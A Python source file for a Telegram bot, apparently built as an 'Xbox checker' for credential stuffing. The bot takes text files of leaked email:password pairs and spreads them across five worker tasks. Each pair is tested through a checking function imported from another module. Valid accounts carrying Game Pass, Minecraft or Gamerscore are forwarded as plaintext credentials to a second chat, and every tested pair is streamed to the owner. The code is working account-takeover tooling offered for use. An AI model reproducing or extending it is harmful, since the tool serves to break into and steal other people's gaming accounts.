# bot.py
import asyncio, io, random, time, logging, traceback
from typing import Dict, List, Tuple

from telegram import Update
from telegram.constants import ParseMode
from telegram.error import RetryAfter, TelegramError
from telegram.ext import (Application, ApplicationBuilder, CommandHandler,
                          MessageHandler, ContextTypes, filters)

from telegram.request import HTTPXRequest

import config
from xbox_core import xbox_check_account, parse_combos_from_text, domain_ok

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s %(message)s",
    level=logging.INFO,
)
log = logging.getLogger("xbox-bot")

# ---------------------------------------------------------------------------
# Shared state
# ---------------------------------------------------------------------------

file_queue: asyncio.Queue = asyncio.Queue(maxsize=config.STACK_LIMIT)
stats_lock = asyncio.Lock()
stats = {
    "files_received": 0, "files_checked": 0, "files_rejected": 0,
    "combos_checked": 0, "hits": 0, "started_at": time.time(),
}
send_lock = asyncio.Lock()      # serialize sends across workers
monitor_buf: List[str] = []     # rolling batch buffer for live monitor
monitor_lock = asyncio.Lock()


# ---------------------------------------------------------------------------
# Telegram send helpers (anti-flood)
# ---------------------------------------------------------------------------

async def _send(bot_app: Application, chat_id: int, text: str) -> None:
    """Send text with jitter + RetryAfter handling."""
    for attempt in range(config.SEND_RETRY_MAX):
        try:
            await asyncio.sleep(random.uniform(*config.SEND_JITTER))
            await bot_app.bot.send_message(
                chat_id=chat_id, text=text, parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
            return
        except RetryAfter as e:
            wait = int(getattr(e, "retry_after", 5)) + 1
            log.warning("flood wait %ss on chat %s", wait, chat_id)
            await asyncio.sleep(wait)
        except TelegramError as e:
            log.warning("send failed (%s) attempt %s", e, attempt + 1)
            await asyncio.sleep(2 * (attempt + 1))
    log.error("giving up send to %s", chat_id)


async def forward_hit(bot_app: Application, email: str, password: str, kind: str, data: dict):
    """Format hit per request and forward via bot 2."""
    label = {
        "gamepass":  data.get("gp_type") or "Game Pass",
        "minecraft": "Minecraft",
        "gscore":    f"Gamerscore {data.get('gamerscore','0')}",
    }.get(kind, kind)

    text = (
        f"<b>Email</b> - {email}\n"
        f"<b>Password</b> - {password}\n"
        f"<b>Subscription</b> - {label}"
    )
    # forward via bot 2
    await _send(bot_app, config.FORWARD_CHAT, text)


async def push_monitor(line: str, bot_app: Application):
    """Batched 15-line/8s live monitor."""
    async with monitor_lock:
        monitor_buf.append(line)
        if len(monitor_buf) >= config.BATCH_LINES:
            chunk = "\n".join(monitor_buf); monitor_buf.clear()
            asyncio.create_task(_send(bot_app, config.OWNER_ID, f"<pre>{chunk}</pre>"))


# ---------------------------------------------------------------------------
# Worker (one "container")
# ---------------------------------------------------------------------------

async def worker(bot_app: Application, worker_id: int):
    log.info("container %s online", worker_id)
    loop = asyncio.get_running_loop()

    while True:
        try:
            filename, combos = await file_queue.get()
        except asyncio.CancelledError:
            return

        try:
            await _send(bot_app, config.OWNER_ID,
                        f"[C{worker_id}] start <b>{filename}</b> — {len(combos)} combos")

            # Run checks concurrently inside this container's own threadpool
            sem = asyncio.Semaphore(config.THREADS_PER_W)
            hits_this_file = 0

            async def check_one(email, password):
                nonlocal hits_this_file
                async with sem:
                    res = await loop.run_in_executor(
                        None, xbox_check_account, email, password, None
                    )
                kind = res.get("status")
                async with stats_lock:
                    stats["combos_checked"] += 1

                # live monitor line, batches at 15
                short = {
                    "gamepass": "GP", "minecraft": "MC", "gscore": "GS",
                    "valid": "XB", "hotmail": "HM", "bad": "BAD",
                    "twofa": "2FA", "locked": "LOCK", "error": "ERR",
                }.get(kind, "?")
                await push_monitor(
                    f"[C{worker_id}] {short:>4} {email}:{password}", bot_app)

                # forward only xbox-perk hits
                if kind in config.FORWARD_KINDS and res.get("data"):
                    await forward_hit(bot_app, email, password, kind, res["data"])
                    hits_this_file += 1
                    async with stats_lock:
                        stats["hits"] += 1

            await asyncio.gather(*(check_one(e, p) for e, p in combos))

            async with stats_lock:
                stats["files_checked"] += 1
            await _send(bot_app, config.OWNER_ID,
                        f"[C{worker_id}] done <b>{filename}</b> — hits {hits_this_file}")

        except asyncio.CancelledError:
            return
        except Exception:
            log.exception("worker %s blew up", worker_id)
            await _send(bot_app, config.OWNER_ID,
                        f"[C{worker_id}] error on <b>{filename}</b>\n"
                        f"<pre>{traceback.format_exc(limit=2)}</pre>")
        finally:
            file_queue.task_done()


# ---------------------------------------------------------------------------
# Monitor flush loop (time-based, backs up the 15-line rule)
# ---------------------------------------------------------------------------

async def monitor_flusher(bot_app: Application):
    while True:
        await asyncio.sleep(config.BATCH_SECONDS)
        async with monitor_lock:
            if monitor_buf:
                chunk = "\n".join(monitor_buf); monitor_buf.clear()
                asyncio.create_task(
                    _send(bot_app, config.OWNER_ID, f"<pre>{chunk}</pre>"))


# ---------------------------------------------------------------------------
# Handlers
# ---------------------------------------------------------------------------

async def cmd_start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID:
        return
    await update.message.reply_text(
        "Xbox checker online.\n"
        "Send a <code>.txt</code> file — I validate domains, queue it, "
        "five containers drain the stack, xbox hits forwarded via bot 2."
    )


async def cmd_queue(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID:
        return
    async with stats_lock:
        await update.message.reply_text(
            f"Queue: {file_queue.qsize()}/{config.STACK_LIMIT}\n"
            f"Files checked: {stats['files_checked']}\n"
            f"Combos: {stats['combos_checked']}\n"
            f"Hits: {stats['hits']}\n"
            f"Rejected: {stats['files_rejected']}\n"
            f"Workers: {config.WORKERS}"
        )


async def on_document(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID:
        return
    doc = update.message.document
    if not doc or not (doc.file_name or "").lower().endswith(".txt"):
        await update.message.reply_text("Only .txt files.")
        return

    # stack-full guard
    if file_queue.full():
        await update.message.reply_text(
            f"Stack full ({config.STACK_LIMIT}). Try again shortly.")
        return

    file = await doc.get_file()
    buf = io.BytesIO()
    await file.download_to_memory(buf)
    text = buf.getvalue().decode("utf-8", errors="ignore")
    combos = parse_combos_from_text(text)

    if not combos:
        await update.message.reply_text(f"{doc.file_name}: no combos found.")
        async with stats_lock: stats["files_rejected"] += 1
        return

    if not domain_ok(combos):
        await update.message.reply_text(
            f"{doc.file_name}: rejected — contains non-allowed domains.")
        async with stats_lock: stats["files_rejected"] += 1
        return

    async with stats_lock: stats["files_received"] += 1
    await file_queue.put((doc.file_name, combos))
    await update.message.reply_text(
        f"Queued {doc.file_name} — {len(combos)} combos "
        f"(queue {file_queue.qsize()}/{config.STACK_LIMIT})"
    )


async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID:
        return
    await update.message.reply_text("Send a .txt file.")


# ---------------------------------------------------------------------------
# Startup / main
# ---------------------------------------------------------------------------

async def post_init(app: Application):
    # give workers a handle to the app for sends
    for i in range(1, config.WORKERS + 1):
        app.create_task(worker(app, i))
    app.create_task(monitor_flusher(app))
    log.info("spawned %s containers + flusher", config.WORKERS)


def main():
    req = HTTPXRequest(connection_pool_size=64)
    app = (ApplicationBuilder()
           .token(config.BOT_TOKEN)
           .request(req)
           .post_init(post_init)
           .build())

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("queue", cmd_queue))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))

    log.info("polling...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()